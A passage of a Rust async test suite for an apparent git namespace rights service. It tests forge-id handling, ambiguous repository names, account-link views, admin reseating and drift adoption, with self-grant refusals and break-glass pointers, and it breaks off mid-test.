    #[tokio::test]
    async fn rc_detached_and_live_same_forge_id_loop() {
        let mut bad_create = 0;
        let mut bad_rename = 0;
        for _run in 0..30u64 {
            let f = fixture().await;
            let ns = bind_bridge(&f).await;
            ok(&adopt(&f, X, &f.bob).await);
            answer_latest_inspect(&f, X, "200").await;
            ev(
                &f,
                &ns,
                json!({ "type": "repoDeleted", "forgeId": "200", "resource": X }),
            )
            .await;
            ok(&adopt(&f, Y, &f.carol).await);
            answer_latest_inspect(&f, Y, "200").await;
            let s = snap(&f).await;
            let yid = s.repo_at(Y).unwrap().id.clone();
            let y_has = s.repo_at(Y).unwrap().forge_id.clone();
            assert_eq!(
                y_has.as_deref(),
                Some("200"),
                "a detached row does not hold a forge id"
            );
            // rename 200 Y -> Z
            let _ = event(
                &f,
                &ns,
                json!({ "type": "repoRenamed", "forgeId": "200", "from": Y, "to": Z }),
            )
            .await;
            let s = snap(&f).await;
            if y_has.is_some() && s.repo_at(Z).map(|r| r.id.clone()) != Some(yid.clone()) {
                bad_rename += 1;
            }
            ev(
                &f,
                &ns,
                json!({ "type": "repoCreatedUnmanaged", "forgeId": "200", "resource": X }),
            )
            .await;
            let s = snap(&f).await;
            let live = live_with_fid(&s, "200");
            if live.len() > 1 {
                bad_create += 1;
            }
        }
        assert_eq!((bad_rename, bad_create), (0, 0));
    }

    /// Inspection: held by a live row -> not recorded; held only by a detached row -> recorded; own id -> fine.
    #[tokio::test]
    async fn rc_inspection_forge_id_rules() {
        for run in 0..20u64 {
            let f = fixture().await;
            let ns = bind_bridge(&f).await;
            // live unmanaged row holds 500
            ev(
                &f,
                &ns,
                json!({ "type": "repoCreatedUnmanaged", "forgeId": "500", "resource": Y }),
            )
            .await;
            ok(&adopt(&f, X, &f.carol).await);
            answer_latest_inspect(&f, X, "500").await;
            let s = snap(&f).await;
            assert_eq!(s.repo_at(X).unwrap().forge_id, None, "run {run}");
            assert_eq!(live_with_fid(&s, "500").len(), 1);
            // a later inspection with a free id is recorded
            ok(&adopt(&f, Z, &f.carol).await);
            answer_latest_inspect(&f, Z, "600").await;
            assert_eq!(
                snap(&f).await.repo_at(Z).unwrap().forge_id.as_deref(),
                Some("600")
            );
            assert_invariants(&snap(&f).await, &format!("run {run}"));
        }
    }

    /// repo_at ambiguity: every write refuses, reads see nothing, events do not add a third.
    #[tokio::test]
    async fn rc_ambiguous_name_every_write_refuses() {
        for run in 0..10u64 {
            let f = fixture_with(GitNsConfig {
                elevated_requires_admin: false,
                ..GitNsConfig::default()
            })
            .await;
            let ns = bind_bridge(&f).await;
            ok(&adopt(&f, X, &f.bob).await);
            answer_latest_inspect(&f, X, "100").await;
            let s = snap(&f).await;
            let orig = s.repo_at(X).unwrap().clone();
            let mut twin = orig.clone();
            twin.id = format!("repo_twin{run}");
            if run % 2 == 1 {
                twin.forge_id = None;
            }
            store::put_repo(&f.vtc.state.git_ns.ks, &twin)
                .await
                .unwrap();
            let s = snap(&f).await;
            assert!(s.lookup_repo(X).is_err());
            assert!(s.repo_at(X).is_none());
            let outs = vec![
                (
                    "grant",
                    grant(&f, &f.admin, &f.carol.did, "git.commit.sign", X).await,
                ),
                ("adopt", adopt(&f, X, &f.carol).await),
                (
                    "create",
                    send(
                        &f.vtc.state,
                        &f.admin,
                        "repo/create",
                        json!({ "namespace": ns, "name": "widgets", "visibility": "public", "owners": [f.bob.did] }),
                    )
                    .await,
                ),
                (
                    "revoke",
                    send(
                        &f.vtc.state,
                        &f.admin,
                        "right/revoke",
                        json!({ "subject": f.bob.did, "right": "git.repo.own", "resource": X }),
                    )
                    .await,
                ),
                (
                    "transfer",
                    send(
                        &f.vtc.state,
                        &f.bob,
                        "repo/transfer",
                        json!({ "resource": X, "to": f.carol.did }),
                    )
                    .await,
                ),
                (
                    "archive",
                    send(
                        &f.vtc.state,
                        &f.admin,
                        "repo/archive",
                        json!({ "resource": X }),
                    )
                    .await,
                ),
            ];
            for (name, out) in outs {
                assert_eq!(
                    code(&out),
                    "unavailable",
                    "run {run} {name}: {}",
                    String::from_utf8_lossy(&out.body)
                );
            }
            // A bridge report of what is at the name now resolves the
            // ambiguity: a governed row there under another forge id has left
            // the name and is detached with its rights. A row with no forge id
            // yet (the odd runs' twin) is the adopted-awaiting-inspection
            // case, and takes up the reported id.
            let _ = event(
                &f,
                &ns,
                json!({ "type": "repoCreatedUnmanaged", "forgeId": "700", "resource": X }),
            )
            .await;
            let s = snap(&f).await;
            let live = live_at(&s, X);
            assert_eq!(live.len(), 1, "run {run}: {:?}", all_at(&s, X));
            assert_eq!(live[0].forge_id.as_deref(), Some("700"));
            let keeps = if twin.forge_id.is_none() {
                assert_eq!(live[0].id, twin.id, "run {run}");
                twin.id.clone()
            } else {
                assert_eq!(live[0].state, RepoState::Unmanaged, "run {run}");
                live[0].id.clone()
            };
            assert_invariants(&s, &format!("run {run}"));
            for id in [&orig.id, &twin.id].into_iter().filter(|id| **id != keeps) {
                assert!(
                    s.rows(&Scope::Repo(id.clone())).is_empty(),
                    "run {run}: {id} kept rights"
                );
                assert!(
                    s.repos
                        .iter()
                        .all(|r| &r.id != id || r.state == RepoState::Detached),
                    "run {run}: {id} still live"
                );
            }
        }
    }
}
// ── follow-ups: git-ns/view 0.2 ─────────────────────────────────────────────

/// Link `who`'s account on `forge` through the bridge, as `accountLinked`.
async fn link_account(f: &Fixture, ns: &str, who: &Party, id: &str, login: &str) {
    let _ = link(f, who).await;
    let job = f.bridge.jobs.lock().unwrap().last().unwrap().1["jobId"].clone();
    ok(&event(
        f,
        ns,
        json!({ "type": "accountLinked", "jobId": job, "account": { "forge": "github.com", "id": id, "login": login } }),
    )
    .await);
}

async fn send_v(state: &AppState, who: &Party, type_uri: &str, payload: Value) -> TrustTaskOutcome {
    let mut doc: TrustTask<Value> =
        vta_sdk::trust_task_sign::build_unsigned(type_uri, payload, &who.did, TEST_VTC_DID)
            .unwrap();
    let key =
        vta_sdk::trust_task_sign::HolderKey::from_did_key(&who.did, &who.secret_multibase).unwrap();
    vta_sdk::trust_task_sign::sign_in_place_with(&mut doc, &key)
        .await
        .unwrap();
    let body = serde_json::to_vec(&doc).unwrap();
    dispatch_trust_task_core(state, &JoinAuthCtx::rest(), &body).await
}

#[tokio::test]
async fn view_returns_only_the_callers_own_linked_accounts() {
    let f = fixture().await;
    let ns = bind_bridge(&f).await;
    link_account(&f, &ns, &f.bob, "9120045", "bob-builds").await;
    // A second forge for Bob, recorded as a link would.
    crate::members::storage::edit_member(&f.vtc.state.members_ks, &f.bob.did, |m| {
        m.extensions["forges"]["codeberg.org"] =
            json!({ "id": "77", "login": "bob-cb", "linkedAt": "2026-09-23T10:00:00Z" });
        true
    })
    .await
    .unwrap();
    link_account(&f, &ns, &f.carol, "5550001", "carol-c").await;

    let bob = ok(&send_v(&f.vtc.state, &f.bob, &uri("view"), json!({})).await);
    let accounts = bob["accounts"].as_array().unwrap();
    assert_eq!(accounts.len(), 2, "{bob}");
    assert!(accounts.iter().all(|a| a["account"]["login"] != "carol-c"));
    assert!(accounts.iter().all(|a| a["linkedAt"].is_string()));

    // Narrowed by a resource: its forge only.
    let bob = ok(&send_v(
        &f.vtc.state,
        &f.bob,
        &uri("view"),
        json!({ "resource": "github.com/acme" }),
    )
    .await);
    assert_eq!(
        bob["accounts"],
        json!([{ "account": { "forge": "github.com", "id": "9120045", "login": "bob-builds" }, "linkedAt": bob["accounts"][0]["linkedAt"] }])
    );

    // An admin sees their own — none — never a member's.
    let admin = ok(&send_v(&f.vtc.state, &f.admin, &uri("view"), json!({})).await);
    assert_eq!(admin["accounts"], json!([]));

    // 0.1 is no longer served.
    let v1 = send_v(&f.vtc.state, &f.bob, &format!("{URI}/view/0.1"), json!({})).await;
    assert_eq!(code(&v1), "unsupportedVersion");

    // Members only.
    let out = send_v(&f.vtc.state, &f.stranger, &uri("view"), json!({})).await;
    assert_eq!(code(&out), "permissionDenied");
}

// ── follow-ups: git-ns/namespace/reseat 0.3 ─────────────────────────────────

async fn reseat(f: &Fixture, who: &Party, ns: &str, subject: &str) -> TrustTaskOutcome {
    send_v(
        &f.vtc.state,
        who,
        RESEAT_URI,
        json!({ "namespace": ns, "subject": subject, "statement": "Alice left; Carol owns most repositories" }),
    )
    .await
}

async fn activate_git_policy(f: &Fixture, source: &str) {
    use crate::policy::model::PolicyPurpose;
    use crate::policy::storage::{new_policy, set_active_policy_id, store_policy};
    let id = uuid::Uuid::new_v4();
    let compiled = crate::policy::engine::compile(source, id).unwrap();
    let mut policy = new_policy(
        PolicyPurpose::GitNamespace,
        source.to_string(),
        *compiled.source_sha256(),
        "test".into(),
        2,
    );
    policy.id = id;
    policy.activated_at = Some(std::time::SystemTime::now());
    store_policy(&f.vtc.state.policies_ks, &policy)
        .await
        .unwrap();
    set_active_policy_id(
        &f.vtc.state.active_policies_ks,
        PolicyPurpose::GitNamespace,
        id,
    )
    .await
    .unwrap();
}

/// A policy that allows everything a member does except `action`.
fn policy_denying(action: &str) -> String {
    format!(
        r#"package vtc.git_namespace

import rego.v1

settings := {{"maintainer_grants_commit": false, "cascade_on_departure": false, "role_drift": "report"}}

default decision := {{"effect": "allow"}}

decision := {{"effect": "deny", "with": {{"code": "not-here", "reason": "this community does not"}}}} if {{
	input.action == "{action}"
}}
"#
    )
}

#[tokio::test]
async fn reseat_restores_an_admin_to_a_headless_namespace_and_answers_every_code() {
    let f = fixture().await;
    let dana = Party::new();
    seed_acl(&f.vtc.state, &dana.did, crate::acl::VtcRole::Admin).await;
    let ns = bind_manual(&f).await;

    // Not headless: the binder still administers it. The refusal names nobody.
    let out = reseat(&f, &dana, &ns, &f.carol.did).await;
    assert_eq!(code(&out), "git-ns/namespace/reseat:notHeadless");
    assert!(!String::from_utf8_lossy(&out.body).contains(&f.admin.did));

    // The only admin leaves: headless.
    crate::acl::delete_acl_entry(&f.vtc.state.acl_ks, &f.admin.did)
        .await
        .unwrap();

    // Step 1 — the capability.
    let out = reseat(&f, &f.bob, &ns, &f.carol.did).await;
    assert_eq!(code(&out), "permissionDenied");
    // Step 2.
    let out = reseat(&f, &dana, "ns_nope", &f.carol.did).await;
    assert_eq!(code(&out), "git-ns:unknownNamespace");
    // Step 4 — separation of duties: reseating to yourself is a self-grant
    // of git.ns.admin, refused with a pointer to break-glass, and nothing is
    // recorded.
    let out = reseat(&f, &dana, &ns, &dana.did).await;
    assert_eq!(code(&out), "git-ns:selfGrantNotAllowed");
    assert!(String::from_utf8_lossy(&out.body).contains("git-ns/right/break-glass"));
    // A console key acting for Dana is Dana: it cannot reseat to her either.
    let console = Party::new();
    crate::acl::console_key::enrol_delegation(
        &f.vtc.state.console_keys_ks,
        &f.vtc.state.acl_ks,
        &console.did,
        &dana.did,
        Some("browser".into()),
        None,
    )
    .await
    .unwrap();
    let out = reseat(&f, &console, &ns, &dana.did).await;
    assert_eq!(code(&out), "git-ns:selfGrantNotAllowed");
    assert!(String::from_utf8_lossy(&out.body).contains("git-ns/right/break-glass"));
    let snap = Snapshot::load(&f.vtc.state.git_ns).await.unwrap();
    assert!(!super::rules::admins(&snap, &ns, super::ops::now()).contains(&dana.did));
    // Step 4 — members only.
    let out = reseat(&f, &dana, &ns, &f.stranger.did).await;
    assert_eq!(code(&out), "git-ns:membersOnly");
    // Step 5.
    activate_git_policy(&f, &policy_denying("namespace.reseat")).await;
    let out = reseat(&f, &dana, &ns, &f.carol.did).await;
    assert_eq!(code(&out), "git-ns:policyDenied");
    crate::policy::default::install_defaults(
        &f.vtc.state.policies_ks,
        &f.vtc.state.active_policies_ks,
    )
    .await
    .unwrap();
    crate::policy::storage::clear_active_policy_id(
        &f.vtc.state.active_policies_ks,
        crate::policy::model::PolicyPurpose::GitNamespace,
    )
    .await
    .unwrap();
    crate::policy::default::install_defaults(
        &f.vtc.state.policies_ks,
        &f.vtc.state.active_policies_ks,
    )
    .await
    .unwrap();

    // Steps 6-8.
    let body = ok(&reseat(&f, &dana, &ns, &f.carol.did).await);
    assert_eq!(body["right"]["subject"], json!(f.carol.did));
    assert_eq!(body["right"]["right"], "git.ns.admin");
    assert_eq!(body["right"]["grantedBy"], json!(dana.did));
    assert!(body["right"].get("expiresAt").is_none());
    assert!(
        body["right"]["reason"]
            .as_str()
            .unwrap()
            .contains("Alice left")
    );
    let snap = Snapshot::load(&f.vtc.state.git_ns).await.unwrap();
    assert!(super::rules::admins(&snap, &ns, super::ops::now()).contains(&f.carol.did));

    // A repeat finds it no longer headless.
    let out = reseat(&f, &dana, &ns, &f.bob.did).await;
    assert_eq!(code(&out), "git-ns/namespace/reseat:notHeadless");
}

#[tokio::test]
async fn reseat_refuses_a_pending_namespace_and_counts_a_lapsed_admin_as_gone() {
    let f = fixture().await;
    // Pending: a bridge bind not yet completed.
    let body = ok(&send(
        &f.vtc.state,
        &f.admin,
        "namespace/bind",
        json!({ "forge": "github.com", "owner": "acme", "mode": "bridge" }),
    )
    .await);
    let pending = body["namespace"]["id"].as_str().unwrap().to_string();
    let out = reseat(&f, &f.admin, &pending, &f.carol.did).await;
    assert_eq!(code(&out), "git-ns:namespaceNotBound");

    // Headless by lapse: the only admin record has expired, unswept.
    let f = fixture().await;
    let ns = bind_manual(&f).await;
    let scope = Scope::Namespace(ns.clone());
    let mut set = store::get_rights(&f.vtc.state.git_ns, &scope)
        .await
        .unwrap();
    for r in &mut set.rows {
        r.expires_at = Some(vti_rooms::clock::parse_rfc3339("2020-01-01T00:00:00Z").unwrap());
    }
    store::put_rights(&f.vtc.state.git_ns, &scope, &set)
        .await
        .unwrap();
    ok(&reseat(&f, &f.admin, &ns, &f.carol.did).await);
}

// ── follow-ups: git-ns/drift/resolve 0.1 ────────────────────────────────────

const RES: &str = "github.com/acme/widgets";

/// A bridge namespace (an organisation), `widgets` owned by Bob with forge id
/// 100, Carol's GitHub account linked, and `drift` reported on `widgets`.
async fn drift_fixture(drift: Value) -> (Fixture, String) {
    let (f, ns) = drift_fixture_unreported(drift).await;
    // A 0.3 bridge reports its map once it serves the namespace.
    report_default_map(&f, &ns).await;
    (f, ns)
}

/// As [`drift_fixture`], before the bridge has reported its role map.
async fn drift_fixture_unreported(drift: Value) -> (Fixture, String) {
    let f = fixture().await;
    let ns = bind_bridge(&f).await;
    adopt_with_forge_id(&f, RES, "100").await;
    link_account(&f, &ns, &f.carol, "5550001", "carol-c").await;
    report_drift(&f, &ns, drift).await;
    (f, ns)
}

async fn report_drift(f: &Fixture, ns: &str, drift: Value) {
    ok(&send(
        &f.vtc.state,
        &f.bridge_party,
        "bridge/event",
        json!({
            "namespace": ns,
            "event": { "type": "protectionChanged", "forgeId": "100", "resource": RES, "requiredCheck": true },
            "drift": drift,
        }),
    )
    .await);
}

fn carol_acct() -> Value {
    json!({ "forge": "github.com", "id": "5550001", "login": "carol-c" })
}

fn eve_acct() -> Value {
    json!({ "forge": "github.com", "id": "5550123", "login": "eve-dev" })
}

/// `git-ns/drift/resolve` 0.3. An adopt names Carol — the one member whose
/// account the fixture links — as the recipient.
async fn resolve(f: &Fixture, who: &Party, drift: Value, action: &str) -> TrustTaskOutcome {
    let subject = (action == "adopt").then(|| f.carol.did.clone());
    resolve_naming(f, who, drift, action, subject.as_deref()).await
}

async fn resolve_naming(
    f: &Fixture,
    who: &Party,
    drift: Value,
    action: &str,
    subject: Option<&str>,
) -> TrustTaskOutcome {
    let mut p = json!({ "resource": RES, "drift": drift, "action": action, "reason": "decided" });
    if let Some(s) = subject {
        p["subject"] = json!(s);
    }
    send_v(&f.vtc.state, who, &uri("drift/resolve"), p).await
}

#[tokio::test]
async fn drift_resolve_adopts_a_members_forge_role_as_the_grant_it_is() {
    let (f, _ns) = drift_fixture(json!([
        { "type": "roleAdded", "resource": RES, "account": carol_acct(), "observed": "maintain" },
        { "type": "requiredCheckMissing", "resource": RES }
    ]))
    .await;
    let body = ok(&resolve(
        &f,
        &f.bob,
        json!({ "type": "roleAdded", "account": carol_acct(), "observed": "maintain" }),
        "adopt",
    )
    .await);
    assert_eq!(body["action"], "adopt");
    assert_eq!(body["right"]["subject"], json!(f.carol.did));
    assert_eq!(body["right"]["right"], "git.repo.maintain");
    assert_eq!(body["right"]["grantedBy"], json!(f.bob.did));
    assert_eq!(body["right"]["reason"], "decided");
    // The other item stays; the adopted one is gone.
    assert_eq!(body["sync"]["state"], "drift");
    assert_eq!(body["sync"]["drift"].as_array().unwrap().len(), 1);
    let snap = Snapshot::load(&f.vtc.state.git_ns).await.unwrap();
    let repo = snap.repo_at(RES).unwrap();
    assert!(
        snap.rows(&Scope::Repo(repo.id.clone()))
            .iter()
            .any(|r| { r.subject == f.carol.did && r.right == super::model::Right::RepoMaintain })
    );
    // Resolved already: not found (a client MAY read that as success).
    let out = resolve(
        &f,
        &f.bob,
        json!({ "type": "roleAdded", "account": carol_acct(), "observed": "maintain" }),
        "adopt",
    )
    .await;
    assert_eq!(code(&out), "git-ns/drift/resolve:driftNotFound");
}

/// Fixed rule 7 of `git-ns/right/grant/0.3` binds an adoption too: the
/// namespace admin (who owns every repository in it, so may resolve drift)
/// adopting the forge `admin` role on their *own* linked account would grant
/// themselves `git.repo.own`. Refused, nothing written, the item still
/// outstanding for another community administrator — or a break-glass.
#[tokio::test]
async fn drift_adopt_of_ones_own_account_into_an_elevated_right_is_a_self_grant() {
    let f = fixture().await;
    let ns = bind_bridge(&f).await;
    adopt_with_forge_id(&f, RES, "100").await;
    // The bridge reports its (default) role map, so the adopt reaches rule 7.
    report_default_map(&f, &ns).await;
    let admin_acct = json!({ "forge": "github.com", "id": "5550077", "login": "admin-a" });
    link_account(&f, &ns, &f.admin, "5550077", "admin-a").await;
    report_drift(
        &f,
        &ns,
        json!([{ "type": "roleAdded", "resource": RES, "account": admin_acct, "observed": "admin" }]),
    )
    .await;

    let out = resolve_naming(
        &f,
        &f.admin,
        json!({ "type": "roleAdded", "account": admin_acct, "observed": "admin" }),
        "adopt",
        Some(&f.admin.did),
    )
    .await;
    assert_eq!(code(&out), "git-ns:selfGrantNotAllowed");
    assert!(
        payload(&out)["message"]
            .as_str()
            .unwrap()
            .contains("break-glass")
    );

    let snap = Snapshot::load(&f.vtc.state.git_ns).await.unwrap();
    let repo = snap.repo_at(RES).unwrap();
    assert!(
        !snap
            .rows(&Scope::Repo(repo.id.clone()))
            .iter()
            .any(|r| r.subject == f.admin.did && r.right == super::model::Right::RepoOwn),
        "a refused self-adoption wrote a right"
    );
    assert_eq!(
        repo.sync.drift.len(),
        1,
        "the drift item stays outstanding for someone who may adopt it"
    );
}

/// drift/resolve 0.3, "Binding the recipient": an adoption grants to the
/// member the resolver named, or to nobody.
#[tokio::test]
async fn drift_resolve_adopts_only_for_the_member_it_names() {
    let (f, ns) = drift_fixture(json!([
        { "type": "roleAdded", "resource": RES, "account": carol_acct(), "observed": "maintain" }
    ]))
    .await;
    let sel = json!({ "type": "roleAdded", "account": carol_acct(), "observed": "maintain" });
    let rows_for = |did: String| {
        let ks = f.vtc.state.git_ns.clone();
        async move {
            let snap = Snapshot::load(&ks).await.unwrap();
            let repo = snap.repo_at(RES).unwrap();
            snap.rows(&Scope::Repo(repo.id.clone()))
                .iter()
                .filter(|r| r.subject == did)
                .count()
        }
    };

    // Naming someone else than the account's member adopts nothing.
    let out = resolve_naming(&f, &f.bob, sel.clone(), "adopt", Some(&f.stranger.did)).await;
    assert_eq!(code(&out), "git-ns/drift/resolve:subjectChanged");
    assert_eq!(rows_for(f.carol.did.clone()).await, 0);
    assert_eq!(rows_for(f.stranger.did.clone()).await, 0);

    // The account relinked after Bob read it — to Bob himself here — and
    // Bob's adoption still names Carol: refused, and nobody gains a right.
    crate::members::storage::edit_member(&f.vtc.state.members_ks, &f.carol.did, |m| {
        m.extensions
            .as_object_mut()
            .is_some_and(|o| o.remove("forges").is_some())
    })
    .await
    .unwrap();
    link_account(&f, &ns, &f.bob, "5550001", "carol-c").await;
    let out = resolve(&f, &f.bob, sel.clone(), "adopt").await;
    assert_eq!(code(&out), "git-ns/drift/resolve:subjectChanged");
    assert_eq!(rows_for(f.carol.did.clone()).await, 0);

    // Named as the account's member now, it adopts.
    let body = ok(&resolve_naming(&f, &f.bob, sel, "adopt", Some(&f.bob.did)).await);
    assert_eq!(body["right"]["subject"], json!(f.bob.did));
}

/// drift/resolve 0.3, adopt step 5: a `roleChanged` adoption is compared
/// with the member's *projected* right (their own-name rights, as the
/// projector lists them), not their effective one. A namespace admin
/// projects to no forge role, so one who holds `maintain` on a repository can
/// have the forge `admin` role they were given there adopted — by someone
/// else (step 6: nobody adopts `own` for themselves).
#[tokio::test]
async fn a_namespace_admin_adopts_a_raise_over_their_own_name_right() {
    let (f, ns) = drift_fixture(json!([])).await;
    // The binder is the namespace's admin; give them `maintain` in their own
    // name, and a linked account.
    ok(&grant(&f, &f.bob, &f.admin.did, "git.repo.maintain", RES).await);
    link_account(&f, &ns, &f.admin, "5550077", "admin-a").await;
    let admin_acct = json!({ "forge": "github.com", "id": "5550077", "login": "admin-a" });
    report_drift(
        &f,
        &ns,
        json!([{ "type": "roleChanged", "resource": RES, "account": admin_acct.clone(),
                 "expected": "maintain", "observed": "admin" }]),
    )
    .await;
    let snap = Snapshot::load(&f.vtc.state.git_ns).await.unwrap();
    let repo = snap.repo_at(RES).unwrap().clone();
    let ns_rec = snap.namespace(&ns).unwrap().clone();
    // Effective: own (implied by ns.admin). Projected: maintain.
    assert!(
        super::rules::effective_on(
            &snap,
            &f.admin.did,
            &repo.resource().unwrap(),
            super::ops::now()
        )
        .contains(&super::model::Right::RepoOwn)
    );
    assert_eq!(
        super::bridge::projected_repo_right(&snap, &ns_rec, &repo, &f.admin.did, super::ops::now()),
        Some(super::model::Right::RepoMaintain)
    );
    let sel = json!({ "type": "roleChanged", "account": admin_acct, "observed": "admin" });
    // Another community administrator who is a namespace admin adopts it.
    let dana = Party::new();
    seed_acl(&f.vtc.state, &dana.did, VtcRole::Admin).await;
    ok(&grant(&f, &f.admin, &dana.did, "git.ns.admin", "github.com/acme").await);
    let body = ok(&resolve_naming(&f, &dana, sel, "adopt", Some(&f.admin.did)).await);
    assert_eq!(body["right"]["right"], "git.repo.own");
    assert_eq!(body["right"]["subject"], json!(f.admin.did));
    assert_eq!(body["right"]["grantedBy"], json!(dana.did));
}

/// drift/resolve 0.3, adopt step 6 — separation of duties: an adoption that
/// would record `git.repo.own` for the resolver themselves is refused
/// `git-ns:selfGrantNotAllowed`, pointing at break-glass, and records
/// nothing — whether they sign themselves or through a console key acting
/// for them. Adopting a lower right for oneself stays allowed.
#[tokio::test]
async fn an_adoption_never_grants_the_resolver_an_elevated_right() {
    let (f, ns) = drift_fixture(json!([])).await;
    ok(&grant(&f, &f.bob, &f.admin.did, "git.repo.maintain", RES).await);
    link_account(&f, &ns, &f.admin, "5550077", "admin-a").await;
    let admin_acct = json!({ "forge": "github.com", "id": "5550077", "login": "admin-a" });
    link_account(&f, &ns, &f.bob, "5550088", "bob-b").await;
    let bob_acct = json!({ "forge": "github.com", "id": "5550088", "login": "bob-b" });
    report_drift(
        &f,
        &ns,
        json!([
            { "type": "roleChanged", "resource": RES, "account": admin_acct.clone(),
              "expected": "maintain", "observed": "admin" },
            { "type": "roleAdded", "resource": RES, "account": bob_acct.clone(), "observed": "maintain" }
        ]),
    )
    .await;
    let sel = json!({ "type": "roleChanged", "account": admin_acct, "observed": "admin" });
    let own_rows = |snap: &Snapshot| {
        let repo = snap.repo_at(RES).unwrap();
        snap.rows(&Scope::Repo(repo.id.clone()))
            .iter()
            .filter(|r| r.subject == f.admin.did && r.right == super::model::Right::RepoOwn)
            .count()
    };

    // The admin, for themselves: refused, before policy, naming break-glass.
    let out = resolve_naming(&f, &f.admin, sel.clone(), "adopt", Some(&f.admin.did)).await;
    assert_eq!(code(&out), "git-ns:selfGrantNotAllowed");
    assert!(String::from_utf8_lossy(&out.body).contains("git-ns/right/break-glass"));

    // A console key acting for the admin is the admin: refused the same.
    let console = Party::new();
    crate::acl::console_key::enrol_delegation(
        &f.vtc.state.console_keys_ks,
        &f.vtc.state.acl_ks,
        &console.did,
        &f.admin.did,
        Some("browser".into()),
        None,
    )
    .await
    .unwrap();
    let out = resolve_naming(&f, &console, sel, "adopt", Some(&f.admin.did)).await;
    assert_eq!(code(&out), "git-ns:selfGrantNotAllowed");

    let snap = Snapshot::load(&f.vtc.state.git_ns).await.unwrap();
    assert_eq!(own_rows(&snap), 0);
    assert_eq!(snap.repo_at(RES).unwrap().sync.drift.len(), 2);

    // `maintain` is not elevated: Bob, an owner, adopts it for himself.
    let body = ok(&resolve_naming(
        &f,
        &f.bob,
        json!({ "type": "roleAdded", "account": bob_acct, "observed": "maintain" }),
        "adopt",
        Some(&f.bob.did),
    )
    .await);
    assert_eq!(body["right"]["right"], "git.repo.maintain");
    assert_eq!(body["right"]["subject"], json!(f.bob.did));
}

/// drift/resolve 0.3 adopt step 6 under the reported role map: where
/// maintainers get forge `admin`, `git.repo.maintain` is elevated
/// (`Right::is_elevated_in`), so an owner cannot adopt a forge `admin` as
/// `maintain` for himself — though another owner can adopt it for him.
#[tokio::test]
async fn a_map_that_gives_maintainers_admin_makes_a_self_adopted_maintain_elevated() {
    let (f, ns) = drift_fixture(json!([])).await;
    ok(&report_role_map(
        &f,
        &ns,
        json!({ "type": "roleMapReported", "roleMap": { "own": "admin", "maintain": "admin", "commit": "none" } }),
    )
    .await);
    link_account(&f, &ns, &f.bob, "5550088", "bob-b").await;
    let bob_acct = json!({ "forge": "github.com", "id": "5550088", "login": "bob-b" });
    report_drift(
        &f,
        &ns,
        json!([{ "type": "roleAdded", "resource": RES, "account": bob_acct.clone(), "observed": "admin" }]),
    )
    .await;
    let sel = json!({ "type": "roleAdded", "account": bob_acct, "observed": "admin" });

    let out = resolve_naming(&f, &f.bob, sel.clone(), "adopt", Some(&f.bob.did)).await;
    assert_eq!(code(&out), "git-ns:selfGrantNotAllowed");
    assert!(String::from_utf8_lossy(&out.body).contains("git.repo.maintain"));
    assert!(!String::from_utf8_lossy(&out.body).contains("break-glass"));
    let snap = Snapshot::load(&f.vtc.state.git_ns).await.unwrap();
    let repo = snap.repo_at(RES).unwrap();
    assert!(
        !snap
            .rows(&Scope::Repo(repo.id.clone()))
            .iter()
            .any(|r| r.subject == f.bob.did && r.right == super::model::Right::RepoMaintain)
    );

    // The community administrator, a namespace admin, adopts it for Bob.
    let body = ok(&resolve_naming(&f, &f.admin, sel, "adopt", Some(&f.bob.did)).await);
    assert_eq!(body["right"]["right"], "git.repo.maintain");
    assert_eq!(body["right"]["subject"], json!(f.bob.did));
}

/// A namespace admin with nothing in their own name has no projected right.
#[tokio::test]
async fn a_namespace_admin_alone_has_no_projected_right() {
    let (f, ns) = drift_fixture(json!([])).await;
    let snap = Snapshot::load(&f.vtc.state.git_ns).await.unwrap();
    let repo = snap.repo_at(RES).unwrap().clone();
    let ns_rec = snap.namespace(&ns).unwrap().clone();
    assert_eq!(
        super::bridge::projected_repo_right(&snap, &ns_rec, &repo, &f.admin.did, super::ops::now()),
        None
    );
    // The repository's explicit owner is projected at own.
    assert_eq!(
        super::bridge::projected_repo_right(&snap, &ns_rec, &repo, &f.bob.did, super::ops::now()),
        Some(super::model::Right::RepoOwn)
    );
}

/// The link check is repeated under the lock the grant is written under.
#[tokio::test]
async fn an_adopted_grant_rechecks_the_link_where_it_is_written() {
    let (f, _ns) = drift_fixture(json!([])).await;
    let holds = |_: &Snapshot| -> super::ops::OpResult<()> { Ok(()) };
    let grant_to = |subject: String| -> vti_specs::git_ns::right::grant::v0_5::Payload {
        serde_json::from_value(
            json!({ "subject": subject, "right": "git.repo.maintain", "resource": RES }),
        )
        .unwrap()
    };
    // Carol's account, expected to be Bob's: refused.
    let wrong = super::ops::LinkedTo {
        forge: "github.com".into(),
        id: "5550001".into(),
        member: f.bob.did.clone(),
    };
    let r = super::ops::right_grant_via(
        &f.vtc.state,
        &f.bob.did,
        grant_to(f.bob.did.clone()),
        Some(super::ops::GrantVia {
            via: "drift.adopt",
            still_holds: &holds,
            linked_to: Some(&wrong),
            op: test_waived_op(),
        }),
    )
    .await;
    assert!(matches!(
        r,
        Err(super::ops::OpError::Declared { code, .. }) if code == super::drift::SUBJECT_CHANGED
    ));
    // An account linked to nobody: accountNotLinked.
    let gone = super::ops::LinkedTo {
        forge: "github.com".into(),
        id: "9999999".into(),
        member: f.carol.did.clone(),
    };
    let r = super::ops::right_grant_via(
        &f.vtc.state,
        &f.bob.did,
        grant_to(f.carol.did.clone()),
        Some(super::ops::GrantVia {
            via: "drift.adopt",
            still_holds: &holds,
            linked_to: Some(&gone),
            op: test_waived_op(),
        }),
    )
    .await;
    assert!(matches!(
        r,
        Err(super::ops::OpError::Declared { code, .. }) if code == super::drift::ACCOUNT_NOT_LINKED
    ));
    // Linked as expected: granted.
    let right = super::ops::LinkedTo {
        forge: "github.com".into(),
        id: "5550001".into(),
        member: f.carol.did.clone(),
    };
    assert!(
        super::ops::right_grant_via(
            &f.vtc.state,
            &f.bob.did,
            grant_to(f.carol.did.clone()),
            Some(super::ops::GrantVia {
                via: "drift.adopt",
                still_holds: &holds,
                linked_to: Some(&right),
                op: test_waived_op(),
            }),
        )
        .await
        .is_ok()
    );
}

/// 0.1 names no recipient: it still reverts, and no longer adopts.
#[tokio::test]
async fn drift_resolve_before_0_4_is_refused_and_changes_nothing() {
    let (f, _ns) = drift_fixture(json!([
        { "type": "roleAdded", "resource": RES, "account": carol_acct(), "observed": "maintain" },
        { "type": "requiredCheckMissing", "resource": RES }
    ]))
    .await;
    for old in ["0.1", "0.3"] {
        let out = send_ver(
            &f.vtc.state,
            &f.bob,
            "drift/resolve",
            old,
